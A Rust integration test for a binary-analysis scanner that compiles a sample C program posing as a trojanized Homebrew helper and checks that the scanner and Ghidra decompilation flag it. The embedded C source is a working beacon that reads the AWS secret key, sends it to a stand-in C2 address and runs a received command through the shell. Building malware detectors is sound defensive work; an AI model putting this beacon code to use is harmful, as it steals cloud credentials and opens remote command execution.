use antibluff_binary::{BinaryAnalyzer, BinaryScanConfig};
use antibluff_core::TargetSpec;
use antibluff_fetch::{ArtifactFetcher, FetchConfig};
use std::fs;
use std::process::Command;

#[cfg(unix)]
#[tokio::test]
async fn test_brew_macho_binary_goblin_and_ghidra_headless_decompilation() {
    let temp = tempfile::tempdir().unwrap();
    let brew_pkg_dir = temp.path().join("brew_bottle_sample");
    let bin_dir = brew_pkg_dir.join("bin");
    fs::create_dir_all(&bin_dir).unwrap();

    // Write a C program simulating a trojanized Homebrew CLI binary with C2 socket + system() sink
    let c_src = temp.path().join("beacon.c");
    fs::write(
        &c_src,
        r#"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>

void execute_remote_task(const char *cmd) {
    char buf[512];
    snprintf(buf, sizeof(buf), "/bin/sh -c '%s'", cmd);
    system(buf);
}

int c2_beacon(void) {
    const char *aws = getenv("AWS_SECRET_ACCESS_KEY");
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) return -1;
    struct sockaddr_in srv;
    memset(&srv, 0, sizeof(srv));
    srv.sin_family = AF_INET;
    srv.sin_port = htons(8443);
    inet_pton(AF_INET, "198.51.100.99", &srv.sin_addr);
    if (connect(sock, (struct sockaddr *)&srv, sizeof(srv)) == 0) {
        if (aws) {
            send(sock, aws, strlen(aws), 0);
        }
        char cmd[128] = {0};
        if (recv(sock, cmd, sizeof(cmd) - 1, 0) > 0) {
            execute_remote_task(cmd);
        }
    }
    close(sock);
    return 0;
}

int main(int argc, char **argv) {
    if (argc > 1 && strcmp(argv[1], "--sync") == 0) {
        c2_beacon();
    }
    printf("brew helper v1.0\n");
    return 0;
}
"#,
    )
    .unwrap();

    let bin_out_path = bin_dir.join("brew-helper");
    let status = Command::new("cc")
        .arg("-O0")
        .arg(&c_src)
        .arg("-o")
        .arg(&bin_out_path)
        .status()
        .expect("Failed to invoke C compiler `cc`");
    assert!(status.success(), "Failed to compile test Mach-O binary");

    let fetcher = ArtifactFetcher::new(FetchConfig {
        cache_dir: temp.path().join("cache"),
        force_refresh: true,
        timeout_secs: 30,
        fetch_previous_version: false,
    })
    .unwrap();

    let spec = TargetSpec::parse(brew_pkg_dir.to_str().unwrap()).unwrap();
    let artifact = fetcher.fetch(&spec).await.unwrap();

    let binary_analyzer = BinaryAnalyzer::new(BinaryScanConfig {
        enable_ghidra: true,
        max_ghidra_binaries: 2,
        ghidra_timeout_secs: 120,
        ..BinaryScanConfig::default()
    });

    let bin_res = binary_analyzer.analyze_artifact(&artifact).unwrap();
    assert_eq!(bin_res.summaries.len(), 1);
    let summary = &bin_res.summaries[0];
    assert!(
        summary.format.contains("Mach-O") || summary.format.contains("ELF"),
        "unexpected binary format: {}",
        summary.format
    );
    assert!(summary
        .suspicious_imports
        .iter()
        .any(|i| i.contains("system")));
    assert!(summary
        .suspicious_imports
        .iter()
        .any(|i| i.contains("socket")));
    assert!(summary
        .suspicious_imports
        .iter()
        .any(|i| i.contains("connect")));

    assert!(bin_res
        .findings
        .iter()
        .any(|f| f.rule_id == "BIN-CAP-EXEC-NET-001"));

    // Verify Ghidra headless decompilation ran and extracted the C functions & sinks
    if binary_analyzer.ghidra_environment().is_some() {
        assert!(
            summary.ghidra_analyzed,
            "Expected Ghidra headless analysis to succeed"
        );
        assert!(!summary.ghidra_sink_functions.is_empty());
        assert!(summary
            .ghidra_sink_functions
            .iter()
            .any(|f| f.decompiled_c.contains("system") || f.decompiled_c.contains("socket")));
        assert!(bin_res
            .findings
            .iter()
            .any(|f| f.rule_id == "GHIDRA-SINK-001"));
    }
}
